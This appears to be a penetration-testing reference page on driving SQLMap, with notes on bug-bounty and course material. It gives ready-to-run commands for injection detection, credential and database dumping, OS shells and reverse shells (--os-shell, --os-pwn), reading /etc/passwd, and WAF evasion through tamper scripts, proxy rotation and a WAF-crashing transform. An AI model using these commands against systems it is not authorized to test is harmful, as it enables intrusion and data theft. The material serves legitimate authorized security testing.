# SQLMap Operation & Tamper Reference

`pentesting-web/sql-injection/sqlmap.md` · **tool** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/sqlmap.md)

> Reference for driving SQLMap: request placement, detection technique selection, DB/data enumeration, OS shell/file access, WAF-evasion tamper scripts, and newer transport/evasion switches.

## Fire when you see (fingerprints)
- A confirmed or suspected SQL injection point in a GET/POST param, cookie, or header
- Captured request available (req.txt from Burp/ZAP)
- WAF present (Cloudflare / Lua-Nginx) requiring tamper-based evasion
- DBMS error messages or boolean/time differentials observed


## Detection
- Mark the injection position with '*' (URL, --data, --cookie, --headers) or let sqlmap auto-find via -p
- Tune --level=5 --risk=3 to widen tested vectors/payloads
- --technique selects methods: B=boolean-blind, E=error-based, U=UNION, S=stacked, T=time-blind, Q=inline/OOB (default order BEUSTQ)
- --string / --not-string to calibrate boolean-blind true/false responses
- --prefix / --suffix to fix the injection context when auto-detection fails; or add payloads to /usr/share/sqlmap/data/xml/payloads/*.xml
- --union-char with an odd value to help UNION detection


## Exploitation
- Enumerate: --current-user --is-dba --hostname --users --passwords --privileges
- Dump: --dbs, --tables -D <db>, --columns -D <db> -T <tbl>, -C <col> --dump, --all
- Injection from a saved request: sqlmap -r req.txt
- Header/method injection: --cookie 'c=*', --headers='x-forwarded-for:127.0.0.1*', --method=PUT
- --eval python one-liner to re-process each payload before send (e.g. re-sign a Flask session cookie)
- Second-order: --second-order '<url-where-payload-surfaces>' (-r first-order request)
- Crawl + auto-exploit: --crawl=1 --forms --batch


## Escalation
- OS command exec: --os-cmd whoami
- Interactive OS shell: --os-shell
- Reverse shell / meterpreter: --os-pwn
- File read: --file-read=/etc/passwd (file write via tamper examples)


## Bypasses
- --tamper=<name> chains WAF-evasion transforms (dir: /usr/share/sqlmap/tamper)
- space2comment / space2dash / space2hash / space2mysqlblank — space obfuscation
- charencode / chardoubleencode / charunicodeencode / base64encode / percentage / overlongutf8 — encoding
- randomcase / randomcomments / versionedkeywords / modsecurityversioned — keyword obfuscation for ModSecurity/MySQL
- between / greatest (replace >), equaltolike (replace =), symboliclogical (AND/OR -> &&/||)
- xforwardedfor / varnish — inject spoofed IP headers
- luanginxmore — POST-only, prepends ~4.2M dummy params to crash poorly configured Lua-Nginx WAFs (e.g. Cloudflare); use with --method=POST, expect huge requests
- --random-agent / --mobile UA spoof; --proxy-file + --proxy-freq N rotate proxies to dodge IP throttling


## Payloads
```
sqlmap -r req.txt --current-user
sqlmap -u 'http://t/?id=1' -p id --technique=BT --batch
sqlmap -u 'http://t' --data 'username=*&password=*'
sqlmap -u 'http://t' --headers='referer:*' --method=PUT
sqlmap http://t/sqli --eval "from flask_unsign import session as s; session=s.sign({'uid':session},secret='SECRET')" --cookie='session=*' --dump
python sqlmap.py -r r.txt --dbms MySQL --second-order 'http://app/wishlist' -v 3
sqlmap -u 'http://t/?id=1' -p id --os-shell
sqlmap -u 'http://t/' --crawl=1 --forms --batch --level=5 --risk=3
```


## Tools
- sqlmap (>=1.9.x)
- SQLMapping (taurusomar.github.io/sqlmapping) command generator
- flask_unsign (with --eval)
- SQLMap Command Builder (vizzdoom)


## Notes
- --http2 forces HTTP/2 (combine with --force-ssl) to slip past front-ends that rate-limit HTTP/1.1
- --offline reuses cached session with zero network traffic; --purge wipes session/output dir
- --batch accepts all default prompt answers (non-interactive)


## Related
- sqlmap/second-order-injection-sqlmap.md
- sql-injection
- WAF bypass


## Added from 3bdo-fathi archive (2026-12-15)

> Paraphrased study notes from https://3bdo-fathi.github.io (summaries of Bug Bounty Bootcamp, OWASP WSTG, HTB Academy, eCPPT and others). Leads for hypotheses, never evidence. Full source notes: skill `bb-hunt-methodology` → `references/`; mirror: `knowledge/3bdo-fathi/`.

*bug-bounty-bootcamp-part-11-sql-injection*
- Single-row targeted proof instead of a dump: `sqlmap -r req.txt --batch -D app -T users -C email --where "id=1" --dump`.
- Throttled blind run with tampers: `sqlmap -r req.txt --technique=BT --delay 1 --level 3 --risk 2 --tamper=space2comment,between,charencode`.
- Cross-check blind findings with ghauri: `ghauri -r request.txt --dbs --batch --confirm`; SQLiPy bridges Burp requests to sqlmap.

*htb-academy-part-18-sqlmap-essentials*
- Per-request anti-CSRF token in the body → --data="id=1&t0ken=<v>" --csrf-token="t0ken" (add --csrf-url if fetched elsewhere); without it every payload is rejected and the param looks clean.
- Param that must change each request (nonce/uid) → --randomize=uid; otherwise the app rejects replays and sqlmap reports not-injectable.
- Blank/garbled extracted values → retry with --no-cast; unusual UNION shape → --union-cols=N (also --union-char/--union-from).
- JSON body: --data='{"id": 1}' --header="Content-Type: application/json" (mark with * if auto-detect misses); cookie params need --level>=2, UA/Referer >=3.
- Identifier-context params (?col=id, sort/order) can still be detected at --level=5 — don't skip them as 'not a value'.
- Floor-scoped extraction: --search -C <name> / --columns to locate, then -C a,b --where "<own row predicate>" or --start=1 --stop=1 for a single proof row — never a bare --dump.
- --tamper=between rewrites > and = into BETWEEN forms — first tamper to try when '<'/'>' or '=' are filtered; --random-agent always (default sqlmap UA is widely blocklisted).
- --file-read writes the fetched file to ~/.local/share/sqlmap/output/<host>/files/<path_with_underscores> — cite that path as evidence; --file-write/--file-dest and --os-shell are operator-approval rungs.
- Vulnerable request may be a JS-driven POST invisible to crawlers/fuzzers (cart/add-item) — capture it from the UI (HAR → request file) and run sqlmap -r; scope with -D/-T.
